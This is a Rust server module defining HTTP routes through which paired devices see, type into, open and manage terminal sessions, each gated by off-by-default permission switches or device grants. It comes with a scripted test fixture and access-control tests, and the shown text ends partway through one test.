//! Sessions: the server's side of the terminals the app runs. What a
//! device may ask about them, one short function each, and what the server
//! asks of the app to answer (`Sessions`).
//!
//! | method, path                      | switch | sends     | 200 answer |
//! |-----------------------------------|--------|-----------|------------|
//! | `GET  /v1/sessions`               | see    | –         | `ListedSessions` |
//! | `POST /v1/sessions`               | open   | `OpenAsk` | `Opened`: the host has looked, so its program runs |
//! | `GET  /v1/sessions/{id}/screen`   | see    | –         | `ScreenText` |
//! | `GET  /v1/sessions/{id}/output`   | see    | –         | the stream of what it writes (`output.rs`) |
//! | `POST /v1/sessions/{id}/keys`     | type   | `Keys`    | `Done`, or `409 not_now` when its program takes none |
//! | `POST /v1/sessions/{id}/size`     | type   | `Size`    | `Done` |
//! | `POST /v1/sessions/{id}/stop`     | type   | `{}`      | `Done` |
//! | `POST /v1/sessions/{id}/remove`   | type   | `{}`      | `Done`: its program is ended, and it leaves the list |
//! | `POST /v1/sessions/{id}/open`     | open   | `{}`      | `Done`: an ended one is started again |
//!
//! The three switches are the person's (`May`), all off until they say
//! otherwise, and asked of the app at every request: `403 seeing_off`,
//! `403 typing_off`, `403 opening_off`. A program on the server's own
//! machine that holds the host's token (`local.rs`) is the person, and is
//! asked for no switch.
//!
//! A device the person gave a grant is asked of that grant instead, and of
//! no switch (`grants.rs`, the one place that decides): one let in to
//! watch passes the routes marked `see` and is refused every other with
//! `403 watch_only` (sizing too: a watcher must not resize the person's
//! terminal); the remote control passes them all. The device is read
//! again from the list at each request, so a grant changed on the server's
//! own machine counts from the next key.
//!
//! ```text
//!   a request ──► guard::caller: local, or a paired device ──► its grant, or its switch ──► the body ──► Sessions (the app)
//!                 (401 not_paired, 403 origin_refused)        (403 watch_only, 403 …_off)   (400, 413)
//! ```
//!
//! The order matters: whoever may not ask is refused before a byte of the
//! body is read, so a stranger cannot make the server take in a body.
//!
//! What a device can never ask, because no route here takes it:
//!
//! - **a command or a program.** A session is opened by its kind, one of
//!   those the app lists; a body that names anything else is refused
//!   (`400 bad_request`), not read past. What a kind runs is the app's to know.
//! - **a folder.** A session a device opens starts where the app decides.
//! - **a file, or a raw ask of the machine.** `keys` and `size` reach one
//!   session's terminal and nothing else; there is no route for more.
//!
//! Typing is as much as a device needs to do all of that by hand, in a
//! shell, as the person: which is why it has a switch of its own, and why
//! the app's card says so in those words.

use crate::grants::Wants;
use crate::guard::{self, Caller};
use crate::output;
use crate::routes::{MOST_BODY, MOST_BODY_WAIT, Nothing, answer, problem_response, read_json, read_json_within};
use crate::shared::Shared;
use crate::wake::Wake;
use actix_web::http::header::CACHE_CONTROL;
use actix_web::rt::time::timeout;
use actix_web::web::{self, Data, Path, Payload};
use actix_web::{HttpRequest, HttpResponse};
use dry_core::remote::{Code, Done, Keys, ListedSessions, MOST_KEYS, May, OpenAsk, Opened, Painted, Problem, ScreenText, SessionCard, Size, Until, Waited, session_id};
use serde_json::Value;
use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

/// The largest `keys` body taken: 48 KB of bytes as base64 (a third
/// longer), and the few letters of JSON around them.
pub const MOST_KEYS_BODY: usize = MOST_KEYS / 3 * 4 + 1024;

/// The longest a route waits for the host to have looked, after it wrote
/// what the host is to do. A host that is stopping never says so.
const MOST_LOOK: Duration = Duration::from_secs(5);

/// What the server asks of the app about its sessions, and the two things
/// only a program on the server's own machine asks of it (`call`, `wait`).
/// Asked at the moment it matters, so the server keeps no copy that could
/// disagree with the app. Every method answers at once: none waits.
pub trait Sessions: Send + Sync {
    /// What a paired device may do with the sessions: the person's
    /// switches, as they are now.
    fn may(&self) -> May;
    /// The kinds a new session can be of, by name.
    fn kinds(&self) -> Vec<String>;
    /// Every session as a card, oldest first. `whole_paths`: for a program
    /// on this machine; a device is told a folder's own name only.
    fn list(&self, whole_paths: bool) -> Vec<SessionCard>;
    /// What the session's screen shows now, as text.
    fn screen(&self, id: &str) -> Result<ScreenText, Problem>;
    /// The bytes that paint the session's screen as it is, with the count
    /// of bytes it is painted up to: both read in one moment.
    fn painted(&self, id: &str) -> Result<Painted, Problem>;
    /// What the session's program wrote since the count `seen`, at most
    /// `most` bytes, with how its terminal stands. `None`: it has no terminal.
    fn follow(&self, id: &str, seen: u64, most: usize) -> Option<Followed>;
    /// Ask for a new session of this kind; its id. Its program starts when
    /// the host next looks (`look`).
    fn open(&self, kind: &str) -> Result<String, Problem>;
    /// Type these bytes into the session, in order after those before.
    fn keys(&self, id: &str, bytes: &[u8]) -> Result<(), Problem>;
    /// Whoever looks at the session has room for this many columns and lines.
    fn size(&self, id: &str, columns: u16, lines: u16) -> Result<(), Problem>;
    /// Ask for the session's program to be stopped; what was done.
    fn stop(&self, id: &str) -> Result<String, Problem>;
    /// Ask for an ended session to be started again; what was done.
    fn open_again(&self, id: &str) -> Result<String, Problem>;
    /// Ask for the session to be removed; what was done.
    fn remove(&self, id: &str) -> Result<String, Problem>;
    /// Every mission, as the app gives it to a program: whole, with its `name`.
    fn missions(&self) -> Vec<Value> {
        Vec::new()
    }
    /// What the person's own tools that stand on the dashboard say, a record each, in this language.
    fn own_tools(&self, _language: &str) -> Vec<Value> {
        Vec::new()
    }
    /// What the app's page of the missions shows, with what whoever asks has open there: `quest`, `item`, `page`,
    /// `step`, `file`, `all` and `language`.
    fn mission_page(&self, _asked: &BTreeMap<String, String>) -> Result<Value, Problem> {
        Err(Problem::new(Code::NotFound, "This app has no page of missions."))
    }
    /// What was said in the chat of one agent of a mission, oldest first.
    fn mission_log(&self, _mission: &str, agent: &str) -> Result<Vec<Value>, Problem> {
        Err(Problem::new(Code::NotFound, format!("{agent}: nobody by that name works on it")))
    }
    /// Call one of the app's tools by name; its own words, or its refusal.
    fn call(&self, tool: &str, arguments: Value) -> Result<String, String>;
    /// Have the host look at what was written, and call `then` once it
    /// has. A host that will not look again lets go of `then` uncalled.
    // (`Box<dyn FnOnce() + Send>`: a function called once, by another
    // thread; as a Java `Runnable` handed over.)
    fn look(&self, then: Box<dyn FnOnce() + Send>);
    /// Something to ask, again and again, whether what is waited for is so
    /// of the session or instance `id`. Refused at once when it never can be.
    fn wait(&self, id: &str, until: Until) -> Result<Box<dyn Waiting>, Problem>;
    /// Call `fed` from now on, from any thread, each time a session's
    /// program wrote, its screen changed size, or it ended. Until this
    /// `Sessions` is let go of.
    fn watch(&self, fed: Arc<dyn Fn() + Send + Sync>);
}

/// What a stream reads of one session's terminal, all in one moment.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Followed {
    /// The bytes written since the count asked from.
    pub bytes: Vec<u8>,
    /// The count just past the last byte given.
    pub at: u64,
    /// The count asked from is kept no longer: the screen must be painted again.
    pub lost: bool,
    /// The count of all bytes written.
    pub fed: u64,
    /// The size of the screen now.
    pub columns: usize,
    pub lines: usize,
    /// Whether the program has ended.
    pub ended: bool,
}

/// One wait, asked each time something changed and a few times a second.
pub trait Waiting {
    /// How the wait ended, when it has: what was waited for is so, or it
    /// can no longer become so. `None`: not yet.
    fn look(&mut self) -> Option<Result<Waited, Problem>>;
}

/// An app with no terminals: nothing is listed, every switch is off, and
/// whatever is asked is refused. For tests and the example.
pub struct NoSessions;

impl Sessions for NoSessions {
    fn may(&self) -> May {
        May::default()
    }

    fn kinds(&self) -> Vec<String> {
        Vec::new()
    }

    fn list(&self, _whole_paths: bool) -> Vec<SessionCard> {
        Vec::new()
    }

    fn screen(&self, id: &str) -> Result<ScreenText, Problem> {
        Err(no_session(id))
    }

    fn painted(&self, id: &str) -> Result<Painted, Problem> {
        Err(no_session(id))
    }

    fn follow(&self, _id: &str, _seen: u64, _most: usize) -> Option<Followed> {
        None
    }

    fn open(&self, kind: &str) -> Result<String, Problem> {
        Err(Problem::new(Code::BadRequest, format!("{kind}: this server runs no sessions.")))
    }

    fn keys(&self, id: &str, _bytes: &[u8]) -> Result<(), Problem> {
        Err(no_session(id))
    }

    fn size(&self, id: &str, _columns: u16, _lines: u16) -> Result<(), Problem> {
        Err(no_session(id))
    }

    fn stop(&self, id: &str) -> Result<String, Problem> {
        Err(no_session(id))
    }

    fn open_again(&self, id: &str) -> Result<String, Problem> {
        Err(no_session(id))
    }

    fn remove(&self, id: &str) -> Result<String, Problem> {
        Err(no_session(id))
    }

    fn call(&self, tool: &str, _arguments: Value) -> Result<String, String> {
        Err(format!("{tool}: this server has no tools to call."))
    }

    fn look(&self, _then: Box<dyn FnOnce() + Send>) {}

    fn wait(&self, id: &str, _until: Until) -> Result<Box<dyn Waiting>, Problem> {
        Err(no_session(id))
    }

    fn watch(&self, _fed: Arc<dyn Fn() + Send + Sync>) {}
}

fn no_session(id: &str) -> Problem {
    Problem::new(Code::NotFound, format!("{id}: no session by that id"))
}

/// The sessions' routes. Given to actix's `App` by `routes::table`.
pub fn table(config: &mut web::ServiceConfig) {
    config
        .route("/v1/sessions", web::get().to(get_sessions))
        .route("/v1/sessions", web::post().to(post_open))
        .route("/v1/sessions/{id}/screen", web::get().to(get_screen))
        .route("/v1/sessions/{id}/output", web::get().to(get_output))
        .route("/v1/sessions/{id}/keys", web::post().to(post_keys))
        .route("/v1/sessions/{id}/size", web::post().to(post_size))
        .route("/v1/sessions/{id}/stop", web::post().to(post_stop))
        .route("/v1/sessions/{id}/open", web::post().to(post_open_again))
        .route("/v1/sessions/{id}/remove", web::post().to(post_remove));
}

async fn get_sessions(request: HttpRequest, shared: Data<Shared>) -> HttpResponse {
    answer(sessions(&request, &shared))
}

async fn get_screen(request: HttpRequest, shared: Data<Shared>, id: Path<String>) -> HttpResponse {
    answer(screen(&request, &shared, &id))
}

async fn get_output(request: HttpRequest, shared: Data<Shared>, id: Path<String>) -> HttpResponse {
    match follow(&request, shared, &id) {
        Ok(response) => response,
        Err(problem) => problem_response(problem),
    }
}

// (The posts below refuse who may not ask before they read the body, and
// wait once more afterwards, where the host has something to start or stop:
// for it to have looked.)

async fn post_open(request: HttpRequest, shared: Data<Shared>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_open(&request, &shared) {
        return problem_response(refused);
    }
    let opened = match read_json::<Value>(&request, body).await {
        Ok(asked) => open(&shared, asked),
        Err(problem) => Err(problem),
    };
    answer(looked_after(&shared, opened).await.map(|id| Opened { done: format!("{id}: opened"), id }))
}

async fn post_keys(request: HttpRequest, shared: Data<Shared>, id: Path<String>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_type(&request, &shared) {
        return problem_response(refused);
    }
    match read_json_within::<Keys>(&request, body, MOST_KEYS_BODY, MOST_BODY_WAIT).await {
        Ok(typed) => answer(keys(&shared, &id, &typed)),
        Err(problem) => problem_response(problem),
    }
}

async fn post_size(request: HttpRequest, shared: Data<Shared>, id: Path<String>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_type(&request, &shared) {
        return problem_response(refused);
    }
    match read_json::<Size>(&request, body).await {
        Ok(wanted) => answer(size(&shared, &id, wanted)),
        Err(problem) => problem_response(problem),
    }
}

async fn post_stop(request: HttpRequest, shared: Data<Shared>, id: Path<String>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_type(&request, &shared) {
        return problem_response(refused);
    }
    let stopped = match read_json::<Nothing>(&request, body).await {
        Ok(_) => session_id(&id).and_then(|id| shared.sessions.stop(id)),
        Err(problem) => Err(problem),
    };
    answer(looked_after(&shared, stopped).await.map(|done| Done { done }))
}

async fn post_remove(request: HttpRequest, shared: Data<Shared>, id: Path<String>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_type(&request, &shared) {
        return problem_response(refused);
    }
    let removed = match read_json::<Nothing>(&request, body).await {
        Ok(_) => session_id(&id).and_then(|id| shared.sessions.remove(id)),
        Err(problem) => Err(problem),
    };
    answer(looked_after(&shared, removed).await.map(|done| Done { done }))
}

async fn post_open_again(request: HttpRequest, shared: Data<Shared>, id: Path<String>, body: Payload) -> HttpResponse {
    if let Err(refused) = may_open(&request, &shared) {
        return problem_response(refused);
    }
    let opened = match read_json::<Nothing>(&request, body).await {
        Ok(_) => session_id(&id).and_then(|id| shared.sessions.open_again(id)),
        Err(problem) => Err(problem),
    };
    answer(looked_after(&shared, opened).await.map(|done| Done { done }))
}

/// Who asks, when they may see the sessions: a local program always, a
/// paired device by its grant, or without one while the person's switch
/// is on.
pub fn may_see(request: &HttpRequest, shared: &Shared) -> Result<Caller, Problem> {
    let caller = guard::caller(request, shared)?;
    asks(&caller, shared, Wants::SeeSessions)?;
    Ok(caller)
}

/// Who asks, when they may type into a session, size it, stop it or remove it.
fn may_type(request: &HttpRequest, shared: &Shared) -> Result<Caller, Problem> {
    let caller = guard::caller(request, shared)?;
    asks(&caller, shared, Wants::TypeIntoSessions)?;
    Ok(caller)
}

/// Who asks, when they may open a session.
fn may_open(request: &HttpRequest, shared: &Shared) -> Result<Caller, Problem> {
    let caller = guard::caller(request, shared)?;
    asks(&caller, shared, Wants::OpenSessions)?;
    Ok(caller)
}

/// Refused unless this caller may do what it asks now. A local program is
/// the person, and is asked of nothing. A device is asked of its grant,
/// or, when it has none, of the person's switch, read now from the app:
/// `Shared::asks`, which is `grants.rs`. `caller` is the device as the
/// list has it at this request.
fn asks(caller: &Caller, shared: &Shared, wants: Wants) -> Result<(), Problem> {
    match caller {
        Caller::Local => Ok(()),
        Caller::Device(device) => shared.asks(device, wants),
    }
}

/// Every session as a card, and the kinds there are.
fn sessions(request: &HttpRequest, shared: &Shared) -> Result<ListedSessions, Problem> {
    let caller = may_see(request, shared)?;
    Ok(ListedSessions { sessions: shared.sessions.list(caller.is_local()), kinds: shared.sessions.kinds() })
}

/// One session's screen, as text.
fn screen(request: &HttpRequest, shared: &Shared, id: &str) -> Result<ScreenText, Problem> {
    may_see(request, shared)?;
    shared.sessions.screen(session_id(id)?)
}

/// The stream of what one session's program writes.
fn follow(request: &HttpRequest, shared: Data<Shared>, id: &str) -> Result<HttpResponse, Problem> {
    let caller = may_see(request, &shared)?;
    let id = session_id(id)?.to_string();
    let body = output::stream(shared, caller, id)?;
    Ok(HttpResponse::Ok().content_type("text/event-stream").insert_header((CACHE_CONTROL, "no-cache")).streaming(body))
}

/// Ask for a new session of the kind the body names: its id. The body is
/// taken as any JSON first, so what it names beside a kind is refused by
/// name, in a sentence, and never passed over.
fn open(shared: &Shared, asked: Value) -> Result<String, Problem> {
    let asked = a_kind_alone(asked)?;
    let kinds = shared.sessions.kinds();
    if !kinds.contains(&asked.kind) {
        return Err(Problem::new(Code::BadRequest, format!("{}: not a session kind this server has ({}).", asked.kind, kinds.join(", "))));
    }
    shared.sessions.open(&asked.kind)
}

/// The kind an opening names, when it names nothing else.
pub fn a_kind_alone(asked: Value) -> Result<OpenAsk, Problem> {
    let more = asked.as_object().and_then(|named| named.keys().find(|name| *name != "kind"));
    if let Some(name) = more {
        let why = format!("A session is opened by its kind alone: `{name}` cannot be given. The server knows what a kind runs, and where.");
        return Err(Problem::new(Code::BadRequest, why));
    }
    serde_json::from_value(asked).map_err(|why| Problem::new(Code::BadRequest, format!("The body does not read: {why}")))
}

/// Type what was sent into one session.
fn keys(shared: &Shared, id: &str, typed: &Keys) -> Result<Done, Problem> {
    let id = session_id(id)?;
    if typed.bytes.len() > MOST_KEYS {
        return Err(Problem::new(Code::TooLarge, format!("More than {} KB to type at once: send it in parts, in order.", MOST_KEYS / 1024)));
    }
    shared.sessions.keys(id, &typed.bytes)?;
    Ok(Done { done: "Typed.".to_string() })
}

/// Tell one session how much room whoever looks at it has.
fn size(shared: &Shared, id: &str, wanted: Size) -> Result<Done, Problem> {
    shared.sessions.size(session_id(id)?, wanted.columns, wanted.lines)?;
    Ok(Done { done: "Sized.".to_string() })
}

/// What was done, once the host has looked at it; a refusal as it is,
/// with nothing to look at.
pub async fn looked_after<T>(shared: &Shared, done: Result<T, Problem>) -> Result<T, Problem> {
    if done.is_ok() {
        host_looked(shared).await;
    }
    done
}

/// Have the host look, and wait until it has: what a route wrote is then
/// what runs. Waits `MOST_LOOK` at most, and no longer than the host lives.
// (`.await`: the server's one thread serves other requests meanwhile. It
// must: a look may stop this very server, which waits for this thread.)
pub async fn host_looked(shared: &Shared) {
    let looked = Wake::new();
    let seen = looked.count();
    let telling = TellsWhenLetGo(looked.clone());
    // Called or let go of uncalled, `telling` is dropped: either ends the wait.
    shared.sessions.look(Box::new(move || drop(telling)));
    let _ = timeout(MOST_LOOK, looked.told_since(seen)).await;
}

/// Tells a wake when it is dropped: so a wait ends whether the function
/// that holds this was called or thrown away.
struct TellsWhenLetGo(Wake);

impl Drop for TellsWhenLetGo {
    fn drop(&mut self) {
        self.0.tell();
    }
}

// (Checked as the program is built: what is typed is the one body that
// may be larger than every other route takes.)
const _: () = assert!(MOST_KEYS_BODY > MOST_BODY);

/// A scripted app for the tests of this crate: one real screen fed by
/// hand, switches a test flips, and a list of all that was asked of it.
#[cfg(test)]
pub mod fixture {
    use super::*;
    use dry_core::machine::{Ended, Mode};
    use dry_core::remote::{KEPT_LINES, SessionState};
    use dry_core::terminal::Screen;
    use std::sync::Mutex;

    /// The one session the scripted app has.
    pub const ID: &str = "shell-3";

    pub struct Scripted {
        pub state: Mutex<State>,
    }

    pub struct State {
        pub may: May,
        /// The session's screen; `None`: it has no terminal.
        pub screen: Option<Screen>,
        /// Every byte fed, and how many of the first are kept no longer.
        pub fed: Vec<u8>,
        pub let_go: usize,
        pub ended: bool,
        /// Everything asked, in order: `open shell`, `keys shell-3 6c73`, …
        pub asked: Vec<String>,
        /// What a call of a tool answers.
        pub tool_says: Result<String, String>,
        pub missions: Vec<Value>,
        /// How many looks were asked for.
        pub looks: usize,
        /// The function `watch` was given.
        pub hook: Option<Arc<dyn Fn() + Send + Sync>>,
    }

    impl Scripted {
        /// One running session, `shell-3`, 20 by 4, with every switch off.
        pub fn new() -> Scripted {
            let state = State { may: May::default(), screen: Some(Screen::new(20, 4)), fed: Vec::new(), let_go: 0, ended: false, asked: Vec::new(), tool_says: Ok("done".into()), missions: Vec::new(), looks: 0, hook: None };
            Scripted { state: Mutex::new(state) }
        }

        /// The same, with the person's switches as given.
        pub fn allowing(may: May) -> Scripted {
            let scripted = Scripted::new();
            scripted.state.lock().unwrap().may = may;
            scripted
        }

        /// The program wrote these bytes; whoever watches is told.
        pub fn writes(&self, bytes: &[u8]) {
            let hook = {
                let mut state = self.state.lock().unwrap();
                state.fed.extend_from_slice(bytes);
                if let Some(screen) = &mut state.screen {
                    screen.write(bytes);
                }
                state.hook.clone()
            };
            if let Some(hook) = hook {
                hook();
            }
        }

        /// Change something, and tell whoever watches.
        pub fn change(&self, change: impl FnOnce(&mut State)) {
            let hook = {
                let mut state = self.state.lock().unwrap();
                change(&mut state);
                state.hook.clone()
            };
            if let Some(hook) = hook {
                hook();
            }
        }

        pub fn asked(&self) -> Vec<String> {
            self.state.lock().unwrap().asked.clone()
        }

        pub fn text(&self) -> String {
            self.state.lock().unwrap().screen.as_ref().map(Screen::text).unwrap_or_default()
        }

        fn known(&self, id: &str) -> Result<(), Problem> {
            if id == ID { Ok(()) } else { Err(no_session(id)) }
        }

        fn note(&self, asked: String) {
            self.state.lock().unwrap().asked.push(asked);
        }
    }

    /// A wait that is over when the screen shows a text, and never otherwise.
    struct UntilShown {
        scripted: Arc<Scripted>,
        text: String,
    }

    impl Waiting for UntilShown {
        fn look(&mut self) -> Option<Result<Waited, Problem>> {
            let shown = self.scripted.text();
            shown.contains(&self.text).then_some(Ok(Waited::Matched { text: shown }))
        }
    }

    // (For `Arc<Scripted>`, so a wait can keep a handle to the app it asks.)
    impl Sessions for Arc<Scripted> {
        fn may(&self) -> May {
            self.state.lock().unwrap().may
        }

        fn kinds(&self) -> Vec<String> {
            vec!["shell".to_string(), "claude".to_string()]
        }

        fn list(&self, whole_paths: bool) -> Vec<SessionCard> {
            let state = self.state.lock().unwrap();
            let (columns, lines) = state.screen.as_ref().map_or((0, 0), |screen| (screen.columns(), screen.lines()));
            let folder = if whole_paths { "/home/ada/notes" } else { "notes" };
            let how = if state.ended { SessionState::Ended(Ended::Code(0)) } else { SessionState::Running };
            vec![SessionCard { id: ID.into(), kind: "shell".into(), mode: Mode::Native, state: how, folder: folder.into(), title: String::new(), columns, lines, version: state.fed.len() as u64 }]
        }

        fn screen(&self, id: &str) -> Result<ScreenText, Problem> {
            self.known(id)?;
            let state = self.state.lock().unwrap();
            let screen = state.screen.as_ref().ok_or_else(|| Problem::new(Code::NotNow, format!("{id}: its terminal is not open, so there is no screen")))?;
            Ok(ScreenText { id: id.into(), columns: screen.columns(), lines: screen.lines(), text: screen.text(), ended: state.ended, seq: state.fed.len() as u64 })
        }

        fn painted(&self, id: &str) -> Result<Painted, Problem> {
            self.known(id)?;
            let state = self.state.lock().unwrap();
            let screen = state.screen.as_ref().ok_or_else(|| Problem::new(Code::NotNow, format!("{id}: its terminal is not open, so there is no screen")))?;
            Ok(Painted { columns: screen.columns(), lines: screen.lines(), seq: state.fed.len() as u64, repaint: screen.repaint(KEPT_LINES) })
        }

        fn follow(&self, id: &str, seen: u64, most: usize) -> Option<Followed> {
            let state = self.state.lock().unwrap();
            let screen = state.screen.as_ref().filter(|_| id == ID)?;
            let fed = state.fed.len() as u64;
            let (columns, lines, ended) = (screen.columns(), screen.lines(), state.ended);
            if seen < state.let_go as u64 || seen > fed {
                return Some(Followed { bytes: Vec::new(), at: fed, lost: true, fed, columns, lines, ended });
            }
            let from = seen as usize;
            let bytes = state.fed[from..(from + most).min(state.fed.len())].to_vec();
            Some(Followed { at: seen + bytes.len() as u64, bytes, lost: false, fed, columns, lines, ended })
        }

        fn open(&self, kind: &str) -> Result<String, Problem> {
            self.note(format!("open {kind}"));
            Ok("shell-4".to_string())
        }

        fn keys(&self, id: &str, bytes: &[u8]) -> Result<(), Problem> {
            self.known(id)?;
            if self.state.lock().unwrap().ended {
                return Err(Problem::new(Code::NotNow, format!("{id}: nothing was typed. Its program is not running, or too much waits for it already.")));
            }
            self.note(format!("keys {id} {}", String::from_utf8_lossy(bytes)));
            Ok(())
        }

        fn size(&self, id: &str, columns: u16, lines: u16) -> Result<(), Problem> {
            self.known(id)?;
            self.note(format!("size {id} {columns}x{lines}"));
            self.change(|state| {
                if let Some(screen) = &mut state.screen {
                    screen.resize(usize::from(columns), usize::from(lines));
                }
            });
            Ok(())
        }

        fn stop(&self, id: &str) -> Result<String, Problem> {
            self.known(id)?;
            self.note(format!("stop {id}"));
            Ok(format!("{id}: stopped"))
        }

        fn open_again(&self, id: &str) -> Result<String, Problem> {
            self.known(id)?;
            self.note(format!("open-again {id}"));
            Ok(format!("{id}: opened again"))
        }

        fn remove(&self, id: &str) -> Result<String, Problem> {
            self.known(id)?;
            self.note(format!("remove {id}"));
            Ok(format!("{id}: removed"))
        }

        fn own_tools(&self, language: &str) -> Vec<Value> {
            vec![serde_json::json!({ "id": "bins", "says": language })]
        }

        fn mission_page(&self, asked: &BTreeMap<String, String>) -> Result<Value, Problem> {
            Ok(serde_json::json!({ "asked": asked }))
        }

        fn missions(&self) -> Vec<Value> {
            self.state.lock().unwrap().missions.clone()
        }

        fn mission_log(&self, _mission: &str, _agent: &str) -> Result<Vec<Value>, Problem> {
            Ok(["first", "second"].map(|words| serde_json::json!({ "words": words })).to_vec())
        }

        fn call(&self, tool: &str, arguments: Value) -> Result<String, String> {
            self.note(format!("call {tool} {arguments}"));
            self.state.lock().unwrap().tool_says.clone()
        }

        fn look(&self, then: Box<dyn FnOnce() + Send>) {
            self.state.lock().unwrap().looks += 1;
            then();
        }

        fn wait(&self, id: &str, until: Until) -> Result<Box<dyn Waiting>, Problem> {
            self.known(id)?;
            match until {
                Until::Text(text) => Ok(Box::new(UntilShown { scripted: Arc::clone(self), text })),
                other => Err(Problem::new(Code::BadRequest, format!("{id}: the scripted app waits for a text only, not {other:?}"))),
            }
        }

        fn watch(&self, fed: Arc<dyn Fn() + Send + Sync>) {
            self.state.lock().unwrap().hook = Some(fed);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::fixture::{ID, Scripted};
    use super::*;
    use crate::devices::{Device, MemoryDevices};
    use crate::pairing::hash;
    use crate::routes::table as routes;
    use actix_web::body::MessageBody;
    use actix_web::dev::{Service, ServiceResponse};
    use actix_web::test::{TestRequest, call_service, init_service, read_body_json};
    use actix_web::{App, rt};
    use base64_of::base64;
    use dry_core::instances::fixture::{Still, asking};
    use serde_json::json;

    const TOKEN: &str = "token-of-d1";
    const LOCAL: &str = "the-hosts-own-token";

    const SEE: May = May { see_sessions: true, type_into_sessions: false, open_sessions: false };
    const TYPE: May = May { see_sessions: false, type_into_sessions: true, open_sessions: false };
    const OPEN: May = May { see_sessions: false, type_into_sessions: false, open_sessions: true };
    const ALL: May = May { see_sessions: true, type_into_sessions: true, open_sessions: true };

    /// Bytes as the base64 text a `keys` body carries, written by the same
    /// code a client's is (`Keys`).
    mod base64_of {
        use dry_core::remote::Keys;

        pub fn base64(bytes: &[u8]) -> String {
            let written = serde_json::to_value(Keys { bytes: bytes.to_vec() }).unwrap();
            written["bytes"].as_str().unwrap().to_string()
        }
    }

    /// A server on port 8443 with the device `d1` paired, a local token,
    /// and the scripted app with the person's switches as given.
    fn shared(may: May) -> (Data<Shared>, Arc<Scripted>) {
        let devices = Arc::new(MemoryDevices::new());
        crate::Devices::add(devices.as_ref(), Device { id: "d1".into(), name: "phone".into(), hash: hash(TOKEN), paired: 1, seen: 1, remote: false, grant: None }).unwrap();
        let scripted = Arc::new(Scripted::allowing(may));
        let shared = Shared::new("Studio Mac", Arc::new(Still::new(vec![asking()])), devices, Arc::new(crate::Fixed { may_start: false }))
            .reached_locally(Some(crate::Local::of(LOCAL)))
            .with_sessions(Arc::new(Arc::clone(&scripted)));
        shared.listens_on(8443);
        (Data::new(shared), scripted)
    }

    /// A request as the paired device sends it, from the home network.
    fn device(request: TestRequest) -> TestRequest {
        request.peer_addr("192.168.1.30:50000".parse().unwrap()).insert_header(("host", "192.168.1.20:8443")).insert_header(("authorization", format!("Bearer {TOKEN}")))
    }

    /// A request as a program on the server's own machine sends it.
    fn local(request: TestRequest) -> TestRequest {
        request.peer_addr("127.0.0.1:50000".parse().unwrap()).insert_header(("host", "127.0.0.1:8443")).insert_header(("authorization", format!("Bearer {LOCAL}")))
    }

    fn post(path: &str, body: Value) -> TestRequest {
        TestRequest::post().uri(path).set_json(body)
    }

    /// The status and the refusal's code of an answer.
    async fn refused<B: MessageBody>(answered: ServiceResponse<B>) -> (u16, Code) {
        let status = answered.status().as_u16();
        (status, read_body_json::<Problem, _>(answered).await.code)
    }

    /// One route: the switch it needs, its name, and a function that
    /// makes its request anew (a request is used up when it is sent).
    type Route = (&'static str, &'static str, fn() -> TestRequest);

    /// Every route of this file, by the switch it needs.
    fn every_route() -> Vec<Route> {
        vec![
            ("see", "GET /v1/sessions", || TestRequest::get().uri("/v1/sessions")),
            ("see", "GET screen", || TestRequest::get().uri("/v1/sessions/shell-3/screen")),
            ("see", "GET output", || TestRequest::get().uri("/v1/sessions/shell-3/output")),
            ("type", "POST keys", || post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" }))),
            ("type", "POST size", || post("/v1/sessions/shell-3/size", json!({ "columns": 100, "lines": 30 }))),
            ("type", "POST stop", || post("/v1/sessions/shell-3/stop", json!({}))),
            ("type", "POST remove", || post("/v1/sessions/shell-3/remove", json!({}))),
            ("open", "POST /v1/sessions", || post("/v1/sessions", json!({ "kind": "shell" }))),
            ("open", "POST open", || post("/v1/sessions/shell-3/open", json!({}))),
        ]
    }

    /// The refusal a device gets on a route that needs the switch `needs`
    /// while it is off.
    fn off(needs: &str) -> (u16, Code) {
        match needs {
            "see" => (403, Code::SeeingOff),
            "type" => (403, Code::TypingOff),
            _ => (403, Code::OpeningOff),
        }
    }

    /// What every route was asked of the app, when all of them are let through.
    const ALL_ASKED: [&str; 6] = ["keys shell-3 ls\n", "size shell-3 100x30", "stop shell-3", "remove shell-3", "open shell", "open-again shell-3"];

    #[test]
    fn every_switch_is_off_by_default_and_each_route_is_refused_with_its_own_code() {
        assert_eq!(Scripted::new().state.lock().unwrap().may, May::default());
        let (shared, scripted) = shared(May::default());
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            for (needs, route, make) in every_route() {
                assert_eq!(refused(call_service(&app, device(make()).to_request()).await).await, off(needs), "{route}");
            }
        });
        assert_eq!(scripted.asked(), Vec::<String>::new(), "nothing refused reached the app");
        assert_eq!(scripted.state.lock().unwrap().looks, 0);
    }

    #[test]
    fn each_switch_lets_its_own_routes_through_and_no_other() {
        for (on, name, asked) in [(SEE, "see", &ALL_ASKED[..0]), (TYPE, "type", &ALL_ASKED[..4]), (OPEN, "open", &ALL_ASKED[4..])] {
            let (shared, scripted) = shared(on);
            rt::System::new().block_on(async {
                let app = init_service(App::new().app_data(shared).configure(routes)).await;
                for (needs, route, make) in every_route() {
                    let answered = call_service(&app, device(make()).to_request()).await;
                    match needs == name {
                        true => assert_eq!(answered.status(), 200, "{route} while {name} is on"),
                        false => assert_eq!(refused(answered).await, off(needs), "{route} while only {name} is on"),
                    }
                }
            });
            assert_eq!(scripted.asked(), asked, "while {name} is on");
        }
    }

    #[test]
    fn a_local_program_uses_every_route_with_every_switch_off() {
        let (shared, scripted) = shared(May::default());
        rt::System::new().block_on(async {
            let app = init_service(App::new().app_data(shared).configure(routes)).await;
            for (_, route, make) in every_route() {
                assert_eq!(call_service(&app, local(make()).to_request()).await.status(), 200, "{route}");
            }
        });
        assert_eq!(scripted.asked(), ALL_ASKED);
        // Each of the four that gave the host something to start or stop
        // waited for it to have looked.
        assert_eq!(scripted.state.lock().unwrap().looks, 4);
    }

    #[test]
    fn what_is_seen_reads_as_the_design_names_it_and_a_device_is_told_a_folders_name_only() {
        let (shared, scripted) = shared(SEE);
